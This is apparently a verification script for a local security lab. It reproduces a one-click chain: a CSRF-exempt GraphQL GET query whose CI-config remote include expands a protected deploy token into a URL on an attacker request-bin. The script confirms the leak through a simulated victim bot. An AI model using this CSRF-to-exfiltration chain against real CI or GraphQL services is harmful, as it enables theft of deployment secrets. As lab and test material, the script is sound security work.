#!/usr/bin/env python3
"""Verify the case01 chain end to end.

This reproduces the real-world case: a GraphQL query sent over GET is exempt
from CSRF protection, but the query itself has a server-side side effect
(remote include + CI variable expansion). A victim browser is simulated by the
bot service, the attacker webhook by the request bin.

Usage: python3 tools/case01/verify.py
"""
import json
import sys
import urllib.parse
import urllib.request

APP = "http://localhost:4004"
BIN = "http://localhost:8030"
BOT = "http://localhost:8031"

# Names used from inside the Docker network.
APP_INTERNAL = "http://case01-app:4000"
BIN_INTERNAL = "http://case01-bin:8030"

FLAG = "FLAG{protected_ci_variable_exfiltrated}"


def http_get(url):
    with urllib.request.urlopen(url, timeout=15) as resp:
        return resp.read().decode()


def gql(query, variables=None, token=None):
    body = {"query": query}
    if variables is not None:
        body["variables"] = variables
    req = urllib.request.Request(
        APP + "/graphql",
        data=json.dumps(body).encode(),
        headers={"content-type": "application/json"},
        method="POST",
    )
    if token:
        req.add_header("authorization", "Bearer " + token)
    with urllib.request.urlopen(req) as resp:
        return json.loads(resp.read().decode())


def main():
    ok = True

    # 1. A GET query without a session is rejected (auth still applies).
    unauth = http_get(APP + "/graphql?" + urllib.parse.urlencode({"query": "{ project(id: 1) { name } }"}))
    step1 = "Authentication required" in unauth
    print(f"[{'PASS' if step1 else 'FAIL'}] GET query without session is rejected")
    ok &= step1

    # 2. Bob can use the unsafe ciConfig primitive on his own project only.
    token = gql('mutation { login(email: "bob@buildgrid.test", password: "bob123") { token } }')["data"]["login"]["token"]
    own = gql(
        "query($c: String!) { ciConfig(projectId: 2, content: $c) { status } }",
        {"c": "include:\n  remote: " + BIN_INTERNAL + "/$SANDBOX_KEY.yaml"},
        token,
    )
    step2 = own.get("data", {}).get("ciConfig", {}).get("status") == "SUCCESS"
    print(f"[{'PASS' if step2 else 'FAIL'}] ciConfig performs a remote include for a project Bob owns")
    ok &= step2

    other = gql(
        "query($c: String!) { ciConfig(projectId: 1, content: $c) { status } }",
        {"c": "include:\n  remote: " + BIN_INTERNAL + "/ping"},
        token,
    )
    step3 = "Forbidden" in json.dumps(other)
    print(f"[{'PASS' if step3 else 'FAIL'}] ciConfig refuses a project Bob does not own")
    ok &= step3

    # 3. One-click chain: victim bot opens the attacker page, the page redirects
    #    to the GET GraphQL query, the query expands the protected variable and
    #    fetches the attacker webhook with the secret in the URL path.
    http_get(BIN + "/clear")

    query = "query($c: String!) { ciConfig(projectId: 1, dryRun: true, content: $c) { status mergedYaml } }"
    variables = {"c": "include:\n  remote: " + BIN_INTERNAL + "/$DEPLOY_TOKEN.yaml"}
    gql_url = APP_INTERNAL + "/graphql?" + urllib.parse.urlencode(
        {"query": query, "variables": json.dumps(variables)}
    )
    exploit_url = BIN_INTERNAL + "/exploit?" + urllib.parse.urlencode({"url": gql_url})
    visit_url = BOT + "/visit?" + urllib.parse.urlencode({"url": exploit_url})

    bot = json.loads(http_get(visit_url))
    step4 = bot.get("status") == 200
    print(f"[{'PASS' if step4 else 'FAIL'}] victim bot followed the attacker redirect")
    ok &= step4

    logs = json.loads(http_get(BIN + "/log"))
    leaked = any(FLAG in entry.get("path", "") for entry in logs)
    print(f"[{'PASS' if leaked else 'FAIL'}] protected CI variable leaked to the attacker webhook")
    ok &= leaked

    if not leaked:
        print("\nrequest bin log:")
        print(json.dumps(logs, indent=2))

    sys.exit(0 if ok else 1)


if __name__ == "__main__":
    main()
